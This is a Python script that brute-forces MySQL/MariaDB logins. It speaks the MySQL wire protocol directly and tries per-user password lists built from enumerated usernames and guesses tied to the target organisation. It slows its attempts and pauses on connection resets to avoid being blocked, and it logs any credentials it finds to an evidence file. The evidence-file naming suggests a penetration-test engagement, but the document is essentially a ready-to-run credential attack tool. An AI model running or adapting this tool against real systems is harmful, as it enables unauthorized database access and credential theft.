#!/usr/bin/env python3
"""
Smart MySQL Brute Force
Uses confirmed usernames from nmap enum + targeted password per user
"""

import socket
import struct
import hashlib
import time
import sys

TARGET = "10.0.0.1"
PORT = 3306
TIMEOUT = 10

# Confirmed usernames from nmap mysql-enum (weakest first)
# Strategy: try username=password and username-specific guesses first
USER_PASS_MAP = {
    "test": [
        "", "test", "Test", "test123", "Test123", "test1234", "Test@123",
        "testing", "Testing1", "test1", "testtest", "tester",
        "password", "123456", "12345678", "admin", "pass",
    ],
    "guest": [
        "", "guest", "Guest", "guest123", "Guest123", "guest1234", "Guest@123",
        "guest1", "guestguest", "welcome", "visitor",
        "password", "123456", "12345678", "admin", "pass",
    ],
    "user": [
        "", "user", "User", "user123", "User123", "user1234", "User@123",
        "user1", "useruser", "password", "pass123",
        "123456", "12345678", "admin",
    ],
    "web": [
        "", "web", "Web", "web123", "Web123", "web1234", "Web@123",
        "webmaster", "website", "web1", "webweb",
        "password", "123456", "12345678", "admin", "pass",
        "targetbank", "target", "wordpress", "wp",
    ],
    "admin": [
        "", "admin", "Admin", "admin123", "Admin123", "admin1234", "Admin@123",
        "administrator", "admin1", "adminadmin", "root",
        "password", "Password1", "P@ssw0rd", "123456", "12345678",
        "targetbank", "target123", "cpanel", "Cpanel123",
        "hostingmsp", "HostingMSP123", "[HOSTING_MSP]",
    ],
    "root": [
        "", "root", "Root", "root123", "Root123", "root1234", "Root@123",
        "toor", "rootroot", "mysql", "mariadb",
        "password", "Password1", "P@ssw0rd", "123456", "12345678",
        "cpanel", "Cpanel123", "changeme", "default",
        "hostingmsp", "HostingMSP123", "[HOSTING_MSP]",
        "targetbank", "target123",
    ],
    "webadmin": [
        "", "webadmin", "Webadmin", "webadmin123", "WebAdmin123", "WebAdmin@123",
        "web123", "admin123", "password", "123456",
        "targetbank", "target", "cpanel",
    ],
    "netadmin": [
        "", "netadmin", "Netadmin", "netadmin123", "NetAdmin123", "NetAdmin@123",
        "network", "net123", "admin123", "password", "123456",
        "hostingmsp", "cpanel",
    ],
    "sysadmin": [
        "", "sysadmin", "Sysadmin", "sysadmin123", "SysAdmin123", "SysAdmin@123",
        "system", "sys123", "admin123", "password", "123456",
        "hostingmsp", "cpanel", "linux",
    ],
    "administrator": [
        "", "administrator", "Administrator", "admin123", "Admin123", "Admin@123",
        "password", "Password1", "P@ssw0rd", "123456",
        "hostingmsp", "cpanel", "targetbank",
    ],
}

def mysql_native_auth(password, salt):
    if not password:
        return b''
    hash1 = hashlib.sha1(password.encode()).digest()
    hash2 = hashlib.sha1(hash1).digest()
    hash3 = hashlib.sha1(salt + hash2).digest()
    return bytes(a ^ b for a, b in zip(hash3, hash1))

def try_login(username, password):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(TIMEOUT)
    try:
        sock.connect((TARGET, PORT))
        data = sock.recv(4096)
        if len(data) < 20:
            return False, "Bad greeting", None

        # Parse greeting
        ver_end = data.index(b'\x00', 5)
        conn_id_start = ver_end + 1
        salt_start = conn_id_start + 4
        salt1 = data[salt_start:salt_start + 8]

        salt2_start = salt_start + 8 + 1 + 2 + 1 + 2 + 2 + 2 + 1 + 10
        if salt2_start < len(data):
            try:
                salt2_end = data.index(b'\x00', salt2_start)
            except ValueError:
                salt2_end = salt2_start + 12
            salt2 = data[salt2_start:salt2_end]
        else:
            salt2 = b''

        full_salt = salt1 + salt2
        auth_hash = mysql_native_auth(password, full_salt)

        # Connection ID for tracking
        conn_id = struct.unpack('<I', data[conn_id_start:conn_id_start+4])[0]

        cap_flags = (0x0001 | 0x0200 | 0x8000 | 0x00080000 | 0x0008 | 0x00200000)
        payload = bytearray()
        payload += struct.pack('<I', cap_flags)
        payload += struct.pack('<I', 16777216)
        payload += bytes([0x21])
        payload += b'\x00' * 23
        payload += username.encode() + b'\x00'
        payload += bytes([len(auth_hash)]) + auth_hash
        payload += b'mysql_native_password\x00'

        pkt = struct.pack('<I', len(payload))[0:3] + bytes([1]) + payload
        sock.send(pkt)

        resp = sock.recv(4096)
        if len(resp) < 5:
            return False, "No response", conn_id

        resp_type = resp[4]
        if resp_type == 0x00:
            return True, "SUCCESS", conn_id
        elif resp_type == 0xff:
            error_code = struct.unpack('<H', resp[5:7])[0]
            if len(resp) > 13:
                error_msg = resp[13:].decode('utf-8', errors='replace').strip('\x00')
            else:
                error_msg = resp[7:].decode('utf-8', errors='replace').strip('\x00')
            return False, f"E{error_code}: {error_msg}", conn_id
        elif resp_type == 0xfe:
            return False, "Auth switch", conn_id
        else:
            return False, f"0x{resp_type:02x}", conn_id

    except socket.timeout:
        return False, "TIMEOUT", None
    except ConnectionRefusedError:
        return False, "REFUSED", None
    except ConnectionResetError:
        return False, "RESET", None
    except Exception as e:
        return False, str(e)[:40], None
    finally:
        sock.close()


# Count total
total = sum(len(v) for v in USER_PASS_MAP.values())

print("=" * 65)
print("  SMART MYSQL BRUTE FORCE — INTELLIGENCE-DRIVEN")
print(f"  Target: {TARGET}:{PORT} (MariaDB 10.6.24)")
print(f"  Users:  {len(USER_PASS_MAP)} confirmed accounts")
print(f"  Total:  {total} targeted combinations")
print(f"  Rate:   1 attempt per 2 seconds (avoid blocking)")
print("=" * 65)

attempt = 0
start_time = time.time()
found = []
blocked_count = 0

for username, passwords in USER_PASS_MAP.items():
    print(f"\n[*] {username} ({len(passwords)} passwords)")

    for password in passwords:
        attempt += 1
        pwd_display = password if password else "(empty)"

        success, msg, conn_id = try_login(username, password)

        if success:
            elapsed = time.time() - start_time
            print(f"\n{'!'*65}")
            print(f"  CREDENTIALS FOUND!")
            print(f"  Username:      {username}")
            print(f"  Password:      {pwd_display}")
            print(f"  Connection ID: {conn_id}")
            print(f"  Attempt:       {attempt}/{total}")
            print(f"  Time:          {elapsed:.1f}s")
            print(f"{'!'*65}")
            print(f"\n  mysql -h {TARGET} -u {username} -p'{password}'")

            found.append((username, password))

            with open('evidence/17_mysql_creds.txt', 'a') as f:
                f.write(f"============================================\n")
                f.write(f"MYSQL CREDENTIAL FOUND\n")
                f.write(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S UTC')}\n")
                f.write(f"Target: {TARGET}:{PORT}\n")
                f.write(f"Username: {username}\n")
                f.write(f"Password: {password}\n")
                f.write(f"Connection ID: {conn_id}\n")
                f.write(f"Attempt: {attempt}\n")
                f.write(f"============================================\n\n")

            # Found one for this user, move to next user
            break

        elif "RESET" in msg or "REFUSED" in msg:
            blocked_count += 1
            print(f"    [{attempt}] {username}:{pwd_display} -> BLOCKED (waiting 30s)")
            time.sleep(30)
            if blocked_count > 5:
                print(f"  [!] Too many blocks, moving to next user")
                break
        elif "TIMEOUT" in msg:
            print(f"    [{attempt}] {username}:{pwd_display} -> TIMEOUT (waiting 10s)")
            time.sleep(10)
        else:
            # Normal auth failure
            status_short = "DENIED" if "Access denied" in msg else msg[:25]
            sys.stdout.write(f"    [{attempt:3d}] {username}:{pwd_display:20s} -> {status_short}\r")
            sys.stdout.flush()
            time.sleep(2)  # Rate limit to avoid blocking

    blocked_count = 0  # Reset for next user
    print()  # New line after each user

elapsed = time.time() - start_time
print(f"\n{'='*65}")
print(f"  SCAN COMPLETE")
print(f"  Attempts:    {attempt}/{total}")
print(f"  Time:        {elapsed:.1f}s ({elapsed/60:.1f} min)")
print(f"  Found:       {len(found)} credential(s)")

if found:
    print(f"\n  VALID CREDENTIALS:")
    for u, p in found:
        print(f"    {u} : {p if p else '(empty)'}")
        print(f"    -> mysql -h {TARGET} -u {u} -p'{p}'")
else:
    print(f"\n  No valid credentials found in targeted list")

print(f"{'='*65}")
